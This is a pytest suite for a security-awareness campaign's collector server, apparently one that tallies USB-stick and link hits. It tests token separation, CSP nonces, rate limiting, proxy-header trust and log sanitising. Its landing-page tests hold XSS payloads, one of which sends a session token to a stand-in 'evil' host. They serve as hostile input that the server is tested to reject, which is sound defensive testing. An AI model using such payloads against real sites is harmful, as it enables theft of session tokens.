import argparse
import json
import socket
import sqlite3
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

import pytest

import coldlight_collector as rc

HIT = {"engagement_id": "E", "run_id": "z1", "timestamp_utc": "2026-01-01T00:00:00+00:00",
       "hostname": "h", "username": "u", "os": "w", "ran_from": "E:"}

# Two tokens, because they are trusted by different people. INGEST is baked
# into the payload and therefore handed to the target population; ADMIN never
# leaves the operator. Tests that confuse them are testing the bug.
INGEST = "ingest-token-for-the-payload"
ADMIN = "dashboard-token-for-the-operator"


def start(tmp_path, name="h.db", **kwargs):
    kwargs.setdefault("token", INGEST)
    kwargs.setdefault("admin_token", ADMIN)
    srv = rc.CollectorServer(("127.0.0.1", 0), db_path=str(tmp_path / name),
                             **kwargs)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


@pytest.fixture
def server(tmp_path):
    srv = start(tmp_path)
    try:
        yield srv
    finally:
        srv.shutdown()


@pytest.fixture
def port(server):
    return server.server_address[1]


def _req(port, method, path, token=None, body=None, raw=None):
    url = f"http://127.0.0.1:{port}{path}"
    data = raw if raw is not None else (json.dumps(body).encode() if body is not None else None)
    req = urllib.request.Request(url, data=data, method=method)
    if token:
        req.add_header("Authorization", "Bearer " + token)
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        resp = urllib.request.urlopen(req, timeout=5)
        return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()


def test_requires_auth(port):
    assert _req(port, "POST", "/awareness/hit", None, HIT)[0] == 401
    assert _req(port, "POST", "/awareness/hit", "bad", HIT)[0] == 401


def test_ingest_and_dedup(port):
    assert json.loads(_req(port, "POST", "/awareness/hit", INGEST, HIT)[1])["new"] is True
    assert json.loads(_req(port, "POST", "/awareness/hit", INGEST, HIT)[1])["new"] is False


def test_oversized_and_bad_json(port):
    assert _req(port, "POST", "/awareness/hit", INGEST, raw=b"x" * (65 * 1024))[0] == 413
    assert _req(port, "POST", "/awareness/hit", INGEST, raw=b"not-json")[0] == 400


def test_stats_gated(port):
    assert _req(port, "GET", "/api/stats")[0] == 401
    _req(port, "POST", "/awareness/hit", INGEST, HIT)
    code, payload = _req(port, "GET", "/api/stats", ADMIN)
    assert code == 200
    assert json.loads(payload)["total_runs"] == 1


def test_dashboard_and_health(port):
    assert _req(port, "GET", "/healthz")[0] == 200
    code, body = _req(port, "GET", "/")
    assert code == 200
    assert "dashboard token" in body


def _get_with_cookie(port, path, cookie=None):
    req = urllib.request.Request(f"http://127.0.0.1:{port}{path}", method="GET")
    if cookie:
        req.add_header("Cookie", cookie)
    resp = urllib.request.urlopen(req, timeout=5)
    set_cookie = resp.headers.get("Set-Cookie")
    return resp.status, resp.read().decode(), set_cookie


def test_landing_tracks_click_and_dedups(port):
    # first visit: 200, training page, a visitor cookie is set
    code, body, set_cookie = _get_with_cookie(port, "/land?c=LINK-TEST&t=flyer")
    assert code == 200
    assert "awareness test" in body.lower()
    assert "<input" not in body.lower()          # benign: no form, no credential capture
    assert set_cookie and "rv=" in set_cookie

    rv = set_cookie.split("rv=", 1)[1].split(";", 1)[0]
    # same visitor revisits -> deduped
    _get_with_cookie(port, "/land?c=LINK-TEST", cookie=f"rv={rv}")
    # a different visitor (no cookie) -> counts separately
    _get_with_cookie(port, "/land?c=LINK-TEST")

    stats = json.loads(_req(port, "GET", "/api/stats", ADMIN)[1])
    assert stats["by_vector"].get("link") == 2
    assert stats["total_runs"] == 2


def test_safelist_excludes_from_stats(tmp_path):
    srv = start(tmp_path, safelist=["host:WS-SECRET-*"])
    try:
        p = srv.server_address[1]
        safe_hit = dict(HIT, run_id="s1", hostname="WS-SECRET-01")
        resp = json.loads(_req(p, "POST", "/awareness/hit", INGEST, safe_hit)[1])
        assert resp["excluded"] is True
        _req(p, "POST", "/awareness/hit", INGEST, HIT)  # normal host
        stats = json.loads(_req(p, "GET", "/api/stats", ADMIN)[1])
        assert stats["total_runs"] == 1       # the excluded one is not counted
        assert stats["excluded_runs"] == 1
    finally:
        srv.shutdown()


# ---------------------------------------------------------------------------
# The landing page accepts input from anyone who can load a URL
# ---------------------------------------------------------------------------

XSS = "<img src=x onerror=\"fetch('//evil/'+sessionStorage.coldlight_tok)\">"

# 28 characters, so it fits inside the 64-character bound. XSS above is 74 and
# the length check alone rejects it -- which meant the charset could be
# loosened to accept markup without a single test noticing.
SHORT_XSS = "<img src=x onerror=alert(1)>"


def _stats(port):
    return json.loads(_req(port, "GET", "/api/stats", ADMIN)[1])


def test_a_markup_label_never_reaches_the_database(port):
    """/land takes no token, and its label used to land in the dashboard's
    innerHTML -- in the origin holding the operator's token."""
    _get_with_cookie(port, "/land?c=" + urllib.parse.quote(XSS))
    assert list(_stats(port)["per_engagement"]) == [rc.INVALID_LABEL]


def test_a_rejected_label_still_counts_the_click(port):
    """The click happened. Dropping the record to be rid of the label would
    under-report a real click, which is worse than losing the label."""
    _get_with_cookie(port, "/land?c=" + urllib.parse.quote(XSS))
    assert _stats(port)["total_runs"] == 1
    assert _stats(port)["by_vector"]["link"] == 1


def test_a_rejected_label_is_counted_so_the_run_can_be_questioned(server):
    _get_with_cookie(server.server_address[1], "/land?c=" + urllib.parse.quote(XSS))
    assert server.counters()["invalid_labels"] == 1


def test_markup_short_enough_to_fit_is_rejected_by_the_charset(port):
    """The charset, not the length bound. A mutation probe loosened
    SAFE_LABEL to accept any non-newline character and the suite stayed
    green, because the only hostile label under test was longer than the
    bound -- so that test was measuring the wrong guard."""
    assert len(SHORT_XSS) < 64
    _get_with_cookie(port, "/land?c=" + urllib.parse.quote(SHORT_XSS))
    assert list(_stats(port)["per_engagement"]) == [rc.INVALID_LABEL]


def test_an_ordinary_label_passes_through_untouched(port):
    _get_with_cookie(port, "/land?c=ENG-2026-11.phase_2")
    assert list(_stats(port)["per_engagement"]) == ["ENG-2026-11.phase_2"]


def test_a_long_label_is_rejected_rather_than_clipped(port):
    """Clipping would invent a campaign id that nobody chose."""
    _get_with_cookie(port, "/land?c=" + "A" * 65)
    assert list(_stats(port)["per_engagement"]) == [rc.INVALID_LABEL]


# ---------------------------------------------------------------------------
# Two tokens
# ---------------------------------------------------------------------------

def test_the_ingest_token_cannot_read_the_dashboard(port):
    """It ships inside the payload and `--stage-config` writes it onto the
    stick, so it belongs to whoever picks one up."""
    _req(port, "POST", "/awareness/hit", INGEST, HIT)
    assert _req(port, "GET", "/api/stats", INGEST)[0] == 401


def test_an_empty_configured_token_authorises_nobody(tmp_path):
    """serve() refuses to start without an ingest token, but the constructor
    is reachable on its own -- and a guard that only holds because another
    layer ran first is not a guard."""
    srv = start(tmp_path, name="empty.db", token="")
    try:
        p = srv.server_address[1]
        assert _req(p, "POST", "/awareness/hit", None, HIT)[0] == 401
        assert _req(p, "POST", "/awareness/hit", "anything-at-all", HIT)[0] == 401
    finally:
        srv.shutdown()


def test_the_dashboard_token_cannot_ingest(port):
    assert _req(port, "POST", "/awareness/hit", ADMIN, HIT)[0] == 401


def test_without_a_dashboard_token_stats_is_unavailable_not_open(tmp_path):
    """503, not a fallback to the ingest token: "no read access configured"
    and "read access for the target population" are different answers."""
    srv = start(tmp_path, name="n.db", admin_token=None)
    try:
        p = srv.server_address[1]
        assert _req(p, "GET", "/api/stats", INGEST)[0] == 503
        assert _req(p, "GET", "/api/stats", ADMIN)[0] == 503
    finally:
        srv.shutdown()


@pytest.fixture
def never_starts(monkeypatch):
    """Make reaching the serve loop a fast, loud failure.

    A test that asserts serve() REFUSES must not be able to start a real
    server when the refusal is removed: serve_forever() blocks, and the test
    hangs instead of failing. A test whose failure mode is a hang is one
    nothing can act on -- not CI, and not a mutation probe, which cannot tell
    "the guard held" from "nothing came back".
    """
    def reached(self):
        raise AssertionError(
            "serve_forever() was reached -- serve() did not refuse")

    monkeypatch.setattr(rc.CollectorServer, "serve_forever", reached)


def test_serve_refuses_a_token_short_enough_to_guess(tmp_path, never_starts):
    with pytest.raises(SystemExit, match="minimum"):
        rc.serve("127.0.0.1", 0, "tok", str(tmp_path / "s.db"))


def test_serve_allows_a_weak_token_when_the_operator_says_so(tmp_path, monkeypatch):
    """A lab needs the escape hatch; a refusal with no way past it gets
    worked around with something worse."""
    started = {}
    monkeypatch.setattr(rc.CollectorServer, "serve_forever",
                        lambda self: started.setdefault("yes", True))
    rc.serve("127.0.0.1", 0, "tok", str(tmp_path / "s.db"),
             admin_token=ADMIN, allow_weak_token=True)
    assert started == {"yes": True}


def test_serve_refuses_one_token_used_for_both(tmp_path, never_starts):
    with pytest.raises(SystemExit, match="must differ"):
        rc.serve("127.0.0.1", 0, INGEST, str(tmp_path / "s.db"),
                 admin_token=INGEST)


def test_serve_generates_a_dashboard_token_rather_than_reusing_ingest(
        tmp_path, monkeypatch, capsys):
    seen = {}
    monkeypatch.setattr(rc.CollectorServer, "serve_forever",
                        lambda self: seen.setdefault("admin", self.admin_token))
    rc.serve("127.0.0.1", 0, INGEST, str(tmp_path / "s.db"))
    assert seen["admin"] and seen["admin"] != INGEST
    out = capsys.readouterr().out
    assert seen["admin"] in out          # printed once, for the operator
    assert "must not go on the sticks" in out


def test_a_token_file_is_preferred_to_the_command_line(tmp_path):
    """argv is readable with `ps` by every local user."""
    path = tmp_path / "t.txt"
    path.write_text(INGEST + "\n", encoding="utf-8")
    args = argparse.Namespace(token="from-argv", token_file=str(path))
    assert rc.resolve_token(args) == INGEST


def test_an_absent_dashboard_token_resolves_to_none(monkeypatch):
    monkeypatch.delenv("COLDLIGHT_ADMIN_TOKEN", raising=False)
    args = argparse.Namespace(admin_token=None, admin_token_file=None)
    assert rc.resolve_admin_token(args) is None


# ---------------------------------------------------------------------------
# Response headers
# ---------------------------------------------------------------------------

def _headers(port, path):
    resp = urllib.request.urlopen(f"http://127.0.0.1:{port}{path}", timeout=5)
    return resp.headers, resp.read().decode()


@pytest.mark.parametrize("path", ["/", "/land"])
def test_every_html_response_carries_a_nonce_csp(port, path):
    headers, body = _headers(port, path)
    csp = headers.get("Content-Security-Policy", "")
    assert "nonce-" in csp
    # 'unsafe-inline' would permit an injected onerror= handler, so a CSP
    # carrying it would be a header that looks like a control and is not one.
    assert "unsafe-inline" not in csp
    assert "default-src 'none'" in csp
    assert "__CSP_NONCE__" not in body


@pytest.mark.parametrize("path", ["/", "/land", "/healthz"])
def test_every_response_refuses_content_sniffing(port, path):
    headers, _body = _headers(port, path)
    assert headers.get("X-Content-Type-Options") == "nosniff"
    assert headers.get("Referrer-Policy") == "no-referrer"
    assert headers.get("Cache-Control") == "no-store"


def test_each_response_gets_its_own_nonce(port):
    """A reused nonce is a constant, and a constant an attacker can read from
    one response is not a nonce."""
    first, _ = _headers(port, "/")
    second, _ = _headers(port, "/")
    assert (first.get("Content-Security-Policy")
            != second.get("Content-Security-Policy"))


def test_the_dashboard_builds_its_dom_rather_than_markup(port):
    """The regression guard for the finding itself: innerHTML is how a value
    from the database became executable markup."""
    _code, body = _req(port, "GET", "/")
    assert "innerHTML" not in body
    assert "replaceChildren" in body
    assert "textContent" in body


def test_the_visitor_cookie_is_httponly_and_plain_http_gets_no_secure(port):
    _code, _body, cookie = _get_with_cookie(port, "/land?c=X")
    assert "HttpOnly" in cookie and "SameSite=Lax" in cookie
    # Secure on a plain-http deployment would stop the cookie working and
    # silently break click de-duplication.
    assert "Secure" not in cookie


def test_an_untrusted_proxy_header_cannot_make_the_cookie_secure(port):
    """Secure on a plain-http deployment stops the cookie working and
    silently breaks click de-duplication, so an unvouched-for claim about the
    transport is not believed."""
    req = urllib.request.Request(f"http://127.0.0.1:{port}/land?c=X")
    req.add_header("X-Forwarded-Proto", "https")
    resp = urllib.request.urlopen(req, timeout=5)
    assert "Secure" not in resp.headers.get("Set-Cookie", "")


def test_behind_a_trusted_tls_proxy_the_cookie_is_secure(tmp_path):
    srv = start(tmp_path, name="tls.db", trust_forwarded_for=True)
    try:
        req = urllib.request.Request(
            f"http://127.0.0.1:{srv.server_address[1]}/land?c=X")
        req.add_header("X-Forwarded-Proto", "https")
        resp = urllib.request.urlopen(req, timeout=5)
        assert "Secure" in resp.headers.get("Set-Cookie", "")
    finally:
        srv.shutdown()


# ---------------------------------------------------------------------------
# Rate limiting
# ---------------------------------------------------------------------------

def test_guessing_the_dashboard_token_is_rate_limited(port):
    """This is the one endpoint where a token would be guessed, and it was
    the one endpoint with no limit."""
    codes = {_req(port, "GET", "/api/stats", f"guess{i}")[0]
             for i in range(rc.RATE_MAX + 5)}
    assert 429 in codes


def test_auth_failures_are_counted(server):
    port = server.server_address[1]
    for i in range(3):
        _req(port, "GET", "/api/stats", f"guess{i}")
    assert server.counters()["auth_failures"] == 3


def test_a_quiet_run_and_an_attacked_run_do_not_look_alike(server):
    assert server.counters()["auth_failures"] == 0
    _req(server.server_address[1], "GET", "/api/stats", "guess")
    assert server.counters()["auth_failures"] == 1


def test_the_rate_table_drops_keys_that_fell_out_of_the_window(server):
    """The key is a network address the client influences and nothing ever
    removed an entry, so the limiter was the cheapest way to exhaust memory."""
    stale = time.monotonic() - (rc.RATE_WINDOW * 10)
    for i in range(rc.RATE_MAX_KEYS + 50):
        server.rate[f"10.0.{i // 256}.{i % 256}"].append(stale)
    before = len(server.rate)
    # Through a route that is actually rate limited: /healthz deliberately is
    # not, so it never consults the table and never prunes it either.
    _get_with_cookie(server.server_address[1], "/land?c=X")
    assert len(server.rate) < before


def test_pruning_keeps_the_key_being_served(server):
    """Its deque is legitimately empty on a first request; dropping it would
    hand that client a fresh budget on every call."""
    now = time.monotonic()
    server.rate["10.1.1.1"].append(now)          # live, must survive
    server.rate["10.2.2.2"].append(now - rc.RATE_WINDOW * 10)   # stale
    server.rate["10.3.3.3"]                      # empty, being served
    server.prune_rate(now, keep="10.3.3.3")
    assert "10.1.1.1" in server.rate
    assert "10.3.3.3" in server.rate
    assert "10.2.2.2" not in server.rate


def test_a_spoofed_forwarded_for_cannot_pick_its_own_bucket(server):
    """Without a proxy in front, trusting the header would let any client
    reset its own rate limit by inventing a new address."""
    req = urllib.request.Request(
        f"http://127.0.0.1:{server.server_address[1]}/land?c=X")
    req.add_header("X-Forwarded-For", "9.9.9.9")
    urllib.request.urlopen(req, timeout=5).read()
    assert "9.9.9.9" not in server.rate
    assert "127.0.0.1" in server.rate


def test_with_a_trusted_proxy_the_client_address_is_the_bucket(tmp_path):
    """Behind a proxy the socket peer is the PROXY, so without this every
    client shares one bucket and one target starves the campaign."""
    srv = start(tmp_path, name="fwd.db", trust_forwarded_for=True)
    try:
        req = urllib.request.Request(
            f"http://127.0.0.1:{srv.server_address[1]}/land?c=X")
        req.add_header("X-Forwarded-For", "203.0.113.7, 9.9.9.9")
        urllib.request.urlopen(req, timeout=5).read()
        # The LAST hop is the one our own proxy appended; earlier entries are
        # client-supplied and may be invented.
        assert "9.9.9.9" in srv.rate
        assert "203.0.113.7" not in srv.rate
    finally:
        srv.shutdown()


def test_a_connection_past_the_ceiling_is_refused(server, monkeypatch):
    """Thread-per-connection with no ceiling lets a client turn open sockets
    into server memory."""
    closed = []
    monkeypatch.setattr(server, "shutdown_request", closed.append)
    for _ in range(rc.MAX_CONNECTIONS):
        assert server._slots.acquire(blocking=False)
    try:
        server.process_request("socket-stand-in", ("10.0.0.1", 1234))
        assert closed == ["socket-stand-in"]
        assert server.counters()["refused_connections"] == 1
    finally:
        for _ in range(rc.MAX_CONNECTIONS):
            server._slots.release()


# ---------------------------------------------------------------------------
# Retention
# ---------------------------------------------------------------------------

def test_a_failing_retention_purge_is_stated_not_swallowed(
        tmp_path, monkeypatch, capsys):
    """A promise about deletion that can fail in silence is worse than no
    promise: the operator believes the data is gone."""
    def boom(*_args, **_kwargs):
        raise sqlite3.OperationalError("database is locked")

    monkeypatch.setattr(rc.rr, "purge", boom)
    srv = start(tmp_path, name="ret.db")
    try:
        srv._start_retention(days=1, interval=0.01)
        deadline = time.monotonic() + 10
        while (srv.counters()["retention_failures"] == 0
               and time.monotonic() < deadline):
            time.sleep(0.02)
        assert srv.counters()["retention_failures"] >= 1
        assert "STILL ON DISK" in capsys.readouterr().err
    finally:
        srv.shutdown()


# ---------------------------------------------------------------------------
# Logging
# ---------------------------------------------------------------------------

def _raw(port, payload: bytes) -> bytes:
    """Speak to the server below urllib, so a malformed request LINE can be
    sent. urllib will not build one."""
    with socket.create_connection(("127.0.0.1", port), timeout=5) as sock:
        sock.sendall(payload)
        sock.settimeout(5)
        chunks = []
        try:
            while True:
                data = sock.recv(4096)
                if not data:
                    break
                chunks.append(data)
        except TimeoutError:
            pass
    return b"".join(chunks)


@pytest.mark.parametrize("payload,expected", [
    (b"GET\r\n\r\n", b"400"),                     # no version
    (b"GET / HTTP/9.9\r\n\r\n", b"505"),          # a version we do not speak
    (b"\x16\x03\x01not-http\r\n\r\n", b"400"),  # TLS hello, plaintext port
    (b"GET / HTTP/1.1 extra\r\n\r\n", b"400"),    # too many words
])
def test_a_malformed_request_line_still_gets_an_answer(
        port, payload, expected, capsys):
    """send_error for a bad request line runs from inside parse_request,
    BEFORE path/command/headers are set. Reading one of those in the request
    log sent the client NOTHING and printed a traceback per attempt -- which
    would bury the security lines the log was added to surface.

    No status line is asserted: with no parseable version the stdlib answers
    as HTTP/0.9, which has none, and sends the error body alone.
    """
    reply = _raw(port, payload)
    assert reply, "the client received nothing at all"
    assert expected in reply
    err = capsys.readouterr().err
    assert "Traceback" not in err
    assert "AttributeError" not in err


@pytest.mark.parametrize("trust", [False, True])
def test_a_malformed_line_is_answered_with_or_without_a_proxy(tmp_path, trust):
    """With --trust-forwarded-for the log also reads `headers`, which is
    unset at the same point."""
    srv = start(tmp_path, name=f"mal-{trust}.db", trust_forwarded_for=trust)
    try:
        reply = _raw(srv.server_address[1], b"GET\r\n\r\n")
        assert reply and b"400" in reply
    finally:
        srv.shutdown()


def test_a_control_character_in_the_path_cannot_forge_a_log_line():
    """The log is evidence. Evidence its subject can write is not evidence."""
    assert "\n" not in rc._printable("GET /land\nfake log line")
    assert rc._printable("ok/path") == "ok/path"


def test_a_bad_token_is_recorded(port, capsys):
    _req(port, "GET", "/api/stats", "wrong-token")
    err = capsys.readouterr().err
    assert "/api/stats" in err
    assert "bad or missing token" in err


def test_a_4xx_is_logged_with_no_auth_failure_to_report(port, capsys):
    """Through a 404, because an auth failure is logged by its own call. The
    earlier version of this test asserted on /api/stats and so proved the
    auth log existed, not the request log -- silencing the request log left
    it green."""
    assert _req(port, "GET", "/no-such-route")[0] == 404
    err = capsys.readouterr().err
    assert "/no-such-route" in err
    assert "404" in err


def test_a_success_stays_quiet_unless_asked_for(port, capsys):
    _req(port, "GET", "/healthz")
    assert "/healthz" not in capsys.readouterr().err
